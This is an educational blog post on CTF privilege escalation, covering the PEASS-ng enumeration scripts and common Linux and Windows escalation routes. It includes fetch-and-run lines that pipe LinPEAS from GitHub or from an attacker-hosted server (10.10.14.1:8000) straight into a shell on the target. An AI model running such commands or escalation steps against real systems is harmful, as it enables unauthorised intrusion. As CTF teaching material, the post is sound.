---
title: "Privilege Escalation 🪜"
date: 2026-12-26T14:20:35+01:00
draft: false
hideLastModified: true
keepImageRatio: true
summaryImage: "img/privilege_escalation.jpg"
summary: "From your first shell to root. An overview of privilege escalation in CTFs, with PEASS-ng as the most important helper."
showInMenu: false
tags: ["Hacking", "CTF"]
---

In a CTF, your first shell is rarely the end.
Most of the time you land on the system as an unprivileged user like `www-data`, while the real goal is `root` or `SYSTEM`.
The way there is **privilege escalation**, often shortened to **PrivEsc**.

{{< notificationBlue >}}
Disclaimer upfront: This post is about hacking techniques that are exclusively intended for educational purposes, training, and legal penetration testing. Only use them on systems that you own or have permission to test.
{{< /notificationBlue >}}

## The Idea 💡

Privilege escalation means going from few rights to more rights.
There are two directions:

- **Horizontal**: You move to another user with similar rights, for example to get at their files.
- **Vertical**: You gain higher rights, so in the end `root` or `SYSTEM`.

The key is almost always **enumeration**: you collect as much information about the system as possible and look for the one mistake that leads to more rights.
This is exactly the legwork that PEASS-ng takes off your hands.

## PEASS-ng 🐧🪟

[PEASS-ng](https://github.com/peass-ng/PEASS-ng/tree/master) (Privilege Escalation Awesome Scripts SUITE) is probably the best known tool for this.
It automatically checks hundreds of known misconfigurations and highlights suspicious findings by color.
The suite has two parts:

- **LinPEAS** for Linux.
- **WinPEAS** for Windows.

The ready-made scripts are available in the [releases](https://github.com/peass-ng/PEASS-ng/releases/latest).

### LinPEAS

The simplest way is to load LinPEAS directly onto the target and run it:

{{< codeWide language="bash" line-numbers="false" >}}
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
{{< /codeWide >}}

Often, though, the target has no internet access. In that case, download the script to your own machine, serve it over a small web server, and fetch it from there:

{{< codeWide language="bash" line-numbers="false" >}}
# On the attacker machine
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
python3 -m http.server 8000

# On the target
curl 10.10.14.1:8000/linpeas.sh | sh
{{< /codeWide >}}

If you do not want to write anything to disk, pipe it straight into the shell, as shown above. That stays in memory only.

LinPEAS marks its findings by likelihood. According to its legend, **red/yellow** means a very likely vulnerability, so that is where you look first.

### WinPEAS

On Windows, you use WinPEAS. There is an `.exe` and a `.bat`:

{{< codeWide language="bash" line-numbers="false" >}}
winpeas.exe
{{< /codeWide >}}

## What to Check Yourself 🔎

PEASS-ng is powerful, but it helps to know the typical routes so you can make sense of the output.

### Linux

- **SUID binaries**: Programs that run with the owner's rights. Find them with `find / -perm -4000 2>/dev/null`. Whether one of them is exploitable is answered by [GTFOBins](https://gtfobins.github.io/).
- **sudo rights**: `sudo -l` shows what you may run as another user without a password.
- **Cron jobs**: Scripts that run regularly, especially if you are allowed to edit them.
- **Capabilities**: `getcap -r / 2>/dev/null`.
- **Kernel version**: `uname -a`. An old kernel is sometimes vulnerable to a ready-made exploit.

### Windows

- **Services**: Wrong permissions or an unquoted service path.
- **Token privileges**: `whoami /priv`. Rights like `SeImpersonatePrivilege` lead to SYSTEM via the "Potato" exploits.
- **Stored credentials** and passwords in files.

A very good, well-organized reference for all of these routes is [HackTricks](https://book.hacktricks.xyz/).

## A Practical Approach 🧭

1. Get a stable shell, ideally a [full TTY](https://book.hacktricks.xyz/generic-methodologies-and-resources/shells/full-ttys).
2. Quick manual checks: `id`, `sudo -l`, `uname -a`.
3. Run PEASS-ng and look at the red findings first.
4. Verify a concrete finding, for example via GTFOBins.
5. Exploit it, and as the new user start the next round of enumeration.

## Cheat Sheet 📝

| Command | Purpose |
| --- | --- |
| `curl …/linpeas.sh \| sh` | Run LinPEAS directly |
| `winpeas.exe` | WinPEAS on Windows |
| `sudo -l` | Allowed sudo commands |
| `find / -perm -4000 2>/dev/null` | Find SUID binaries |
| `getcap -r / 2>/dev/null` | Find capabilities |
| `uname -a` | Kernel version |
| `whoami /priv` | Token privileges (Windows) |

The most important takeaway: PrivEsc is 90 % thorough enumeration. PEASS-ng does most of that for you; you just have to read the findings correctly. 🚩
